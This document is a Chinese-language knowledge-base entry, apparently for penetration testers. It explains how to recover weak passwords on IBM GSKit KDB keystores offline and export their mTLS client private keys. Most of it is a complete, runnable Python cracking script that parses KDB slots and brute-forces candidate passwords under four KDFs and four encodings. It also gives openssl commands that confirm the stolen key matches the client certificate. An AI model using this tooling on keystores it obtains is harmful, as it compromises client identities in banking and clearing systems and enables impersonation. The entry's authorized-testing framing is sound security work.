# IBM GSKit CMS KDB(.kdb) 私钥槽位：离线弱口令还原 → 导出 mTLS 客户端私钥

> **本条纠正 kb `pkcs12-pfx-offline-weakpass-mac-oracle` §7 的判断**：那里写「KDB 私钥用 PKCS#12 KDF + MD2、需要组合试」，实测是错的——GSKit KDB 的私钥保护算法是
> `pbeWithMD2AndDES-CBC`（OID 1.2.840.113549.1.5.1），KDF 为 **PKCS#5 v1.5 PBKDF1-MD2**。
> 按 PKCS#12 KDF 跑再多候选也不会命中（本环境此前 574 条候选全败、误记为「未判定」，正是 KDF 判错）。

## 0. 前置条件与适用面

- 已拿到 `.kdb` 本地副本（来源不限：IBM i IFS / FTP、SMB 共享、应用配置目录、备份包、部署产物）。
- 目标为 IBM CMS Key Database（GSKit，IBM i / AIX / WebSphere MQ / 银行间与清算集成客户端密钥库常见）。
- 工具：`python3` + `pycryptodome`（DES）、`openssl 3.x`。**全程离线**，不连目标、不产生失败认证日志。
- 纪律：只读本地副本；解出的私钥只在授权范围内做一次 mTLS 握手验证，不做业务调用。

## 1. 先判格式：这不是 PKCS#12

```bash
file x.kdb; xxd -l 64 x.kdb
openssl pkcs12 -in x.kdb -noout -info   # 期望报错：could not read any data / d2i_PKCS12
```

- PKCS#12 的 DER 首字节是 `30 82` 且 `openssl pkcs12` 能解析（报 Mac verify error 也算能解析）。
- KDB 用 `openssl pkcs12` 直接报解析失败 → 转本条流程。**不要**再去跑 `pfx_mac_oracle.sh`，MAC oracle 对 KDB 无效。

## 2. KDB 槽位表结构（大端）

```
offset 0x10 (4B) = slot_size（每槽字节数）
offset 0x14 (4B) = record_count
第 k 条记录的块起点 = 88 + slot_size * k
  +0 .. +3   保留/类型
  +4 .. +7   idx        （槽位序号，报告里用它标识，如 idx=3 / idx=9）
  +8 .. +11  payload_len
  +12        payload    （通常是 SEQUENCE { INTEGER idx, [2] { SEQUENCE { cert, EncryptedPrivateKeyInfo, ... } } }）
```

`payload_len` 合理性检查：`0 < payload_len <= slot_size - 12` 且不越界，否则跳过。

## 3. 在记录里定位 EncryptedPrivateKeyInfo

递归遍历 payload 的 DER 子结构，找满足下面形状的 SEQUENCE：

```
SEQUENCE {
  SEQUENCE {                      # AlgorithmIdentifier
    OID  = 1.2.840.113549.1.5.1   # pbeWithMD2AndDES-CBC  （也有 1.2.840.113549.1.12.1.x 的 PBES2 变体）
    SEQUENCE { OCTET STRING salt, INTEGER iter }   # iter 常见 = 5
  }
  OCTET STRING ciphertext
}
```

对应 hex OID 前缀：`2a864886f70d010501`（PBES1/MD2-DES）或 `2a864886f70d010c01…`（PBES2）。

## 4. KDF 判型（本条的核心）

```python
# PKCS#5 v1.5 PBKDF1-MD2：DK = MD2^c(pw || salt) 取 16 字节
h = md2(pw_bytes + salt)
for _ in range(iter - 1):
    h = md2(h)
key, iv = h[0:8], h[8:16]
pt = DES.new(key, DES.MODE_CBC, iv).decrypt(ct)
```

要点：

1. **不是** `pkcs12_kdf`（那套 D/S/P 拼接 + B 平移的做法只用于 PKCS#12）。
2. MD2 不在 OpenSSL 3 默认 provider 里（`-md2` 常被禁用），用纯 Python 实现（脚本内含 RFC 1319 版本，已用 `md2(b'')=8350e5a3e24c153df2275c9f80692773`、`md2(b'abc')=da853b0d3f88d99b30283a69e6ded6bb` 校验）。
3. `iter` 一般很小（本例 5），因此几百候选 × 4 编码 × 4 KDF 也是秒级。
4. 口令编码必须枚举：`bmp16be+NUL`（PKCS#12 惯例）、`bmp16be`、`latin1`、`utf8`。本例命中的是 **latin1**——只试 BMPString 会漏。

## 5. 判定条件（双条件，缺一不可）

1. PKCS#7 padding 合法：`1 <= pt[-1] <= 8` 且末尾 `pad` 个字节相等；
2. 去 padding 后是合法 PKCS#8 PrivateKeyInfo：

```
SEQUENCE {
  INTEGER 0
  SEQUENCE { OID 1.2.840.113549.1.1.1 (rsaEncryption), ... }
  OCTET STRING
}
```

两者同时成立才记 HIT。单看 padding 在 1/256 量级会误报，必须再叠 DER 结构校验。

## 6. 必做自测（没有这句，全不命中毫无意义）

脚本 `self_test()` 会：用 4 种 KDF × 4 种编码加密一个构造的 PKCS#8，再用同一检测器解密识别，并断言错口令不通过。

期望输出：

```
[*] positive self-test OK: 16/16 encrypt->detect, wrong-pw zero false positive
```

（本题材实测 16/16、0 误报。）

## 7. 命中后：导出并证明私钥可用

```bash
# kdb_hit_<label>_idx<N>.pkcs8.der 是裸 PKCS#8 DER
openssl pkcs8 -inform DER -nocrypt -in kdb_hit_QA_idx3.pkcs8.der -out k.pem
openssl pkey -in k.pem -check -noout          # 期望 Key is valid
openssl pkey -in k.pem -pubout -out pub.pem
openssl dgst -sha256 -sign k.pem -out sig msg && \
openssl dgst -sha256 -verify pub.pem -signature sig msg   # 期望 Verified OK

# 与 KDB 内切出的叶子证书比对（KDB 里的证书同样按 30 82 段切片后喂 openssl）
openssl rsa  -in k.pem -noout -modulus
openssl x509 -inform DER -in cand_00X.der -noout -modulus -subject -serial -dates
```

两侧 modulus 相同 = 私钥属于该客户端证书。

## 8. 交叉验证：同一把密钥的两条独立路径

若同批还有 `.pfx`（口令相同），分别用 `openssl pkcs12 -nodes` 和本条脚本解出私钥，比较 modulus：

- 相同 → 两个独立容器保护同一把 mTLS 客户端私钥，泄露结论更硬；
- 不同 → 是不同密钥对（常见于生产/预生产各一套），不要混为一谈。

## 9. 失败原因表

| 现象 | 原因 | 处理 |
|---|---|---|
| `openssl pkcs12` 直接解析失败 | 是 GSKit KDB，不是 PKCS#12 | 走本条流程，别用 MAC oracle |
| 全部候选不命中，但自测通过 | 候选语料不对 / 编码不在 4 种里 | 扩语料：文件名前缀、CN、serial 末段、profile 名、年份；确认 iter/salt 解析正确 |
| 自测就失败 | MD2 实现或 KDF 变体写错 | 先对 RFC 1319 测试向量；确认 `key=DK[0:8], iv=DK[8:16]` |
| padding 通过但 DER 不是 PKCS#8 | 只是碰巧 padding 合法（误报） | 必须靠 OID `2a864886f70d010101` + SEQUENCE 结构过滤 |
| `-md2` 相关报错 | OpenSSL 3 默认不加载 MD2 | 用脚本内纯 Python MD2，不要依赖 openssl |
| 解出的私钥 modulus 与"第一张证书"不一致 | 切出来的第一段常是 CA/中间证书 | 逐段切、逐张比，只认与私钥相同的叶子 |
| 生产库换候选仍不命中 | 生产与 QA 是两套密钥、两套口令 | 记「未判定」，**不要**写成「口令强/不存在弱口令」 |

## 10. 结论口径

- 私钥能导出、`openssl pkey -check` 通过、modulus 与叶子证书一致 → 可写「该客户端身份的私钥已完全泄露」。
- 仅解出口令/容器可读、私钥未导出 → 只写「容器可读 / 口令已还原」。
- 未命中候选 → 只写「未判定」。目标可能在用另一对密钥或强口令，本轮无结论。

## 11. 取证清单

- `.kdb` 的 sha256 + 字节数；槽位表解析输出（slot_size、record_count、每个 idx 的 oid/salt/iter/ctlen）
- `self_test` 原文（16/16 + 0 误报）
- 命中记录：idx、编码、KDF 名、pkcs8_oid；口令按脱敏规则记 `<REDACTED>`
- 导出私钥：`pkey -check` 输出、modulus、与证书 modulus 对比
- 未命中对照：KDB 名 + idx + 尝试组合数 + `hit=False`（标明"未判定"）
- 若解出 mTLS 私钥，报告里脱敏客户名/CN/serial，私钥不落报告

## 12. 脚本（原样）

```python
#!/usr/bin/env python3
"""Offline Stage-2 candidate test for IBM GSKit KDB encrypted PKCS#8 records.
Pure offline. No network. 4 KDF schemes x 4 password encodings, with positive
self-test (constructed PKCS#8 encrypted under each scheme must be detected and
wrong passwords must not produce false positives).

用法：改 main() 里的 CAND_FILE 与 targets 路径后 `python3 kdb_stage2.py`。
依赖：pip install pycryptodome
"""
import struct, sys, hashlib, itertools, json

from Crypto.Cipher import DES

# ---------------- MD2 (RFC 1319) ----------------
S = [
 41,46,67,201,162,216,124,1,61,54,84,161,236,240,6,19,98,167,5,243,192,199,115,140,152,147,43,217,188,76,130,202,
 30,155,87,60,253,212,224,22,103,66,111,24,138,23,229,18,190,78,196,214,218,158,222,73,160,251,245,142,187,47,238,122,
 169,104,121,145,21,178,7,63,148,194,16,137,11,34,95,33,128,127,93,154,90,144,50,39,53,62,204,231,191,247,151,3,
 255,25,48,179,72,165,181,209,215,94,146,42,172,86,170,198,79,184,56,210,150,164,125,182,118,252,107,226,156,116,4,241,
 69,157,112,89,100,113,135,32,134,91,207,101,230,45,168,2,27,96,37,173,174,176,185,246,28,70,97,105,52,64,126,15,
 85,71,163,35,221,81,175,58,195,92,249,206,186,197,234,38,44,83,13,110,133,40,132,9,211,223,205,244,65,129,77,82,
 106,220,55,200,108,193,171,250,36,225,123,8,12,189,177,74,120,136,149,139,227,99,232,109,233,203,213,254,59,0,29,57,
 242,239,183,14,102,88,208,228,166,119,114,248,235,117,75,10,49,68,80,180,143,237,31,26,219,153,141,51,159,17,131,20
]
def md2(data: bytes) -> bytes:
    pad = 16 - (len(data) % 16)
    data = data + bytes([pad]) * pad
    c = bytearray(16); L = 0
    for i in range(0, len(data), 16):
        blk = data[i:i+16]
        for j in range(16):
            c[j] ^= S[blk[j] ^ L]
            L = c[j]
    data = data + bytes(c)
    x = bytearray(48)
    for i in range(0, len(data), 16):
        blk = data[i:i+16]
        for j in range(16):
            x[16+j] = blk[j]
            x[32+j] = blk[j] ^ x[j]
        t = 0
        for j in range(18):
            for k in range(48):
                x[k] ^= S[t]; t = x[k]
            t = (t + j) & 0xff
    return bytes(x[:16])

# ---------------- minimal DER ----------------
def der_tlv(buf, off=0):
    tag = buf[off]; off += 1
    l = buf[off]; off += 1
    if l & 0x80:
        n = l & 0x7f
        l = int.from_bytes(buf[off:off+n], 'big'); off += n
    return tag, buf[off:off+l], off + l

def der_walk(buf):
    off = 0
    while off < len(buf):
        hdr = off
        tag = buf[off]; off += 1
        l = buf[off]; off += 1
        if l & 0x80:
            n = l & 0x7f
            l = int.from_bytes(buf[off:off+n], 'big'); off += n
        yield tag, buf[off:off+l], hdr, off
        off += l

def der_encode(tag, content):
    l = len(content)
    if l < 0x80:
        return bytes([tag, l]) + content
    lb = l.to_bytes((l.bit_length()+7)//8, 'big')
    return bytes([tag, 0x80 | len(lb)]) + lb + content

class MD2Hash:
    """hashlib-compatible wrapper around our pure-python MD2."""
    digest_size = 16
    block_size = 16
    name = 'md2'
    def __init__(self, data=b''):
        self._buf = bytes(data)
    def update(self, d):
        self._buf += bytes(d)
    def digest(self):
        return md2(self._buf)
    def hexdigest(self):
        return self.digest().hex()

# ---------------- PKCS#12 KDF ----------------
def pkcs12_kdf(hashfn, password: bytes, salt: bytes, iterations: int, n: int, idbyte: int):
    u = hashfn().digest_size
    v = hashfn().block_size
    D = bytes([idbyte]) * v
    S = (salt * ((len(salt)+v-1)//v + 1))[:((len(salt)+v-1)//v)*v] if salt else b''
    P = (password * ((len(password)+v-1)//v + 1))[:((len(password)+v-1)//v)*v] if password else b''
    I = bytearray(S + P)
    out = b''
    while len(out) < n:
        H = hashfn(D + bytes(I)).digest()
        for _ in range(iterations - 1):
            H = hashfn(H).digest()
        A = H
        out += A
        B = (A * ((v + len(A) - 1)//len(A) + 1))[:v]
        for off in range(0, len(I), v):
            chunk = int.from_bytes(I[off:off+v], 'big')
            val = (chunk + int.from_bytes(B, 'big') + 1) % (1 << (8*v))
            I[off:off+v] = val.to_bytes(v, 'big')
    return out[:n]

# ---------------- 4 KDF schemes ----------------
def kdf_pkcs12_md2(pw, salt, it, need):
    key = pkcs12_kdf(MD2Hash, pw, salt, it, 8, 1)
    iv = pkcs12_kdf(MD2Hash, pw, salt, it, 8, 2)
    return key, iv

def kdf_pkcs12_sha1(pw, salt, it, need):
    key = pkcs12_kdf(hashlib.sha1, pw, salt, it, 8, 1)
    iv = pkcs12_kdf(hashlib.sha1, pw, salt, it, 8, 2)
    return key, iv

def kdf_pkcs5v15_md2(pw, salt, it, need):
    # PBKDF1: DK = MD2^c(pw||salt) -> 16 bytes; key=DK[0:8], iv=DK[8:16]
    h = md2(pw + salt)
    for _ in range(it - 1):
        h = md2(h)
    if len(h) < 16:
        return None
    return h[:8], h[8:16]

def kdf_pbkdf2_sha1(pw, salt, it, need):
    dk = hashlib.pbkdf2_hmac('sha1', pw, salt, max(it, 1), 16)
    return dk[:8], dk[8:16]

KDFS = [
    ('pkcs12-md2', kdf_pkcs12_md2),
    ('pkcs12-sha1', kdf_pkcs12_sha1),
    ('pkcs5v1.5-md2', kdf_pkcs5v15_md2),
    ('pbkdf2-sha1', kdf_pbkdf2_sha1),
]

def pw_variants(pw):
    return [
        ('bmp16be+NUL', pw.encode('utf-16-be') + b'\x00\x00'),
        ('bmp16be', pw.encode('utf-16-be')),
        ('latin1', pw.encode('latin-1', 'replace')),
        ('utf8', pw.encode('utf-8')),
    ]

# ---------------- PKCS#8 sanity check ----------------
def is_pkcs8(body):
    try:
        t, b, _ = der_tlv(body, 0)
        if t != 0x30:
            return None
        i = list(der_walk(b))
        if len(i) < 2:
            return None
        if i[0][0] != 0x02 or i[0][1] != b'\x00':
            return None
        if i[1][0] != 0x30:
            return None
        oid = list(der_walk(i[1][1]))[0][1]
        return oid.hex()
    except Exception:
        return None

def try_decrypt(kdf, pw_bytes, salt, it, ct, strict_pad=False):
    kv = kdf(pw_bytes, salt, it, 16)
    if not kv:
        return None
    key, iv = kv
    pt = DES.new(key, DES.MODE_CBC, iv).decrypt(ct)
    pad = pt[-1]
    if pad < 1 or pad > 8:
        return None
    if pt[-pad:] != bytes([pad]) * pad:
        return None
    body = pt[:-pad]
    oid = is_pkcs8(body)
    if oid is None:
        return None
    return body, oid

def encrypt_pkcs8(kdf, pw_bytes, salt, it, plain):
    # PKCS#7 pad to 8
    pad = 8 - (len(plain) % 8)
    data = plain + bytes([pad]) * pad
    key, iv = kdf(pw_bytes, salt, it, 16)
    return DES.new(key, DES.MODE_CBC, iv).encrypt(data)

# ---------------- KDB record parsing ----------------
def parse_kdb(path):
    d = open(path, 'rb').read()
    slot = struct.unpack('>I', d[0x10:0x14])[0]
    n = struct.unpack('>I', d[0x14:0x18])[0]
    recs = []
    for k in range(n):
        b = 88 + slot*k
        idx = struct.unpack('>I', d[b+4:b+8])[0]
        ln = struct.unpack('>I', d[b+8:b+12])[0]
        if 0 < ln <= slot - 12 and b + 12 + ln <= len(d):
            recs.append((idx, d[b+12:b+12+ln]))
    return recs

def find_epki(rec, maxdepth=3):
    """rec = SEQUENCE { INTEGER idx, [2] { SEQUENCE { cert SEQ, EncryptedPrivateKeyInfo SEQ, ... } } }
    Recursively search any SEQUENCE that looks like EncryptedPrivateKeyInfo:
      SEQUENCE { AlgorithmIdentifier SEQUENCE{ OID pbe..., params }, OCTET STRING ct }
    Return dict(salt, iter, ct) or None."""
    def looks_epki(v):
        try:
            sub = list(der_walk(v))
        except Exception:
            return None
        if len(sub) < 2 or sub[0][0] != 0x30 or sub[1][0] != 0x04:
            return None
        try:
            alg = list(der_walk(sub[0][1]))
        except Exception:
            return None
        if len(alg) < 2 or alg[0][0] != 0x06:
            return None
        oid = alg[0][1].hex()
        if oid != '2a864886f70d010501' and not oid.startswith('2a864886f70d010c01'):
            return None
        try:
            params = list(der_walk(alg[1][1]))
        except Exception:
            return None
        if len(params) < 2:
            return None
        return {'oid': oid, 'salt': params[0][1],
                'iter': int.from_bytes(params[1][1], 'big'), 'ct': sub[1][1]}

    def walk(tag, val, depth):
        if tag == 0x30:
            r = looks_epki(val)
            if r:
                return r
        if depth <= 0:
            return None
        try:
            children = list(der_walk(val))
        except Exception:
            return None
        for (t, v, h, c) in children:
            r = walk(t, v, depth - 1)
            if r:
                return r
        return None

    t, body, _ = der_tlv(rec, 0)
    if t != 0x30:
        return None
    # skip INTEGER idx, walk the rest
    for (tg, val, h, c) in list(der_walk(body))[1:]:
        r = walk(tg, val, maxdepth)
        if r:
            return r
    return None

# ---------------- self-test ----------------
def self_test():
    print('[*] MD2 vectors:', md2(b'').hex(), md2(b'abc').hex())
    assert md2(b'').hex() == '8350e5a3e24c153df2275c9f80692773'
    assert md2(b'abc').hex() == 'da853b0d3f88d99b30283a69e6ded6bb'
    # construct a fake PKCS#8 PrivateKeyInfo (RSA OID 1.2.840.113549.1.1.1)
    rsa_oid = der_encode(0x06, bytes.fromhex('2a864886f70d010101'))
    alg = der_encode(0x30, rsa_oid + der_encode(0x05, b''))
    octs = der_encode(0x04, b'\x30' + bytes([120]) + bytes(range(120)))
    pki = der_encode(0x30, der_encode(0x02, b'\x00') + alg + octs)
    ok = 0
    salt = bytes.fromhex('319416f2cd350c4c')
    for name, kdf in KDFS:
        for ename, pw in pw_variants('TestPw9'):
            ct = encrypt_pkcs8(kdf, pw, salt, 5, pki)
            r = try_decrypt(kdf, pw, salt, 5, ct)
            assert r is not None, f'self-test FAIL {name}/{ename}'
            # wrong password must not validate
            bad = pw_variants('WrongPw9')[0][1]
            r2 = try_decrypt(kdf, bad, salt, 5, ct)
            assert r2 is None, f'FALSE POSITIVE {name}/{ename}'
            ok += 1
    print(f'[*] positive self-test OK: {ok}/16 encrypt->detect, wrong-pw zero false positive')

# ---------------- main ----------------
def main():
    self_test()
    cands = []
    seen = set()
    for ln in open('cands.txt', encoding='utf-8', errors='replace'):   # <-- 改成你的候选文件
        pw = ln.rstrip('\n')
        if not pw or pw.startswith('#') or pw in seen:
            continue
        seen.add(pw); cands.append(pw)
    # 最优先的 6 位纯数字默认口令提到首位
    if '123456' in cands:
        cands.remove('123456'); cands.insert(0, '123456')
    print(f'[*] candidates: {len(cands)}')

    targets = [
        ('PR_<label>',  '/path/to/<PR>.KDB'),        # <-- 改成实际路径
        ('QA_<label>',  '/path/to/<QA>.kdb'),
    ]
    hits = []
    stats = []
    for label, path in targets:
        recs = parse_kdb(path)
        targets_parsed = []
        for idx, rec in recs:
            p = find_epki(rec)
            if p:
                targets_parsed.append((idx, p))
        print(f'[*] {label}: slots={len(recs)} epki_records={[i for i,_ in targets_parsed]}')
        for idx, p in targets_parsed:
            print(f'    idx={idx} oid={p["oid"]} salt={p["salt"].hex()} iter={p["iter"]} ctlen={len(p["ct"])}')
            tried = 0
            for pw in cands:
                for ename, pb in pw_variants(pw):
                    for name, kdf in KDFS:
                        tried += 1
                        r = try_decrypt(kdf, pb, p['salt'], p['iter'], p['ct'])
                        if r:
                            body, oid = r
                            print(f'[+] HIT {label} idx={idx} pw={pw!r} enc={ename} kdf={name} pkcs8_oid={oid}')
                            hits.append({'kdb': label, 'idx': idx, 'pw': pw, 'enc': ename,
                                         'kdf': name, 'pkcs8_oid': oid,
                                         'pem': body.hex()})
                            open(f'kdb_hit_{label}_idx{idx}.pkcs8.der', 'wb').write(body)
                            open(f'kdb_hit_{label}_idx{idx}.meta.json', 'w').write(json.dumps(hits[-1], indent=1))
                if hits and hits[-1]['kdb'] == label and hits[-1]['idx'] == idx:
                    break
            stats.append({'kdb': label, 'idx': idx, 'tried': tried,
                          'hit': bool([h for h in hits if h['kdb'] == label and h['idx'] == idx])})
    json.dump({'hits': hits, 'stats': stats}, open('kdb_stage2_results.json', 'w'), indent=1)
    print('[*] done. hits=', len(hits))

if __name__ == '__main__':
    main()
```

> 注：脚本中的候选文件与 targets 路径、`if '123456' in cands` 的首位优先级，按你的实际语料调整；其余逻辑（MD2、4 KDF、4 编码、PKCS#8 判定、自测）直接可用。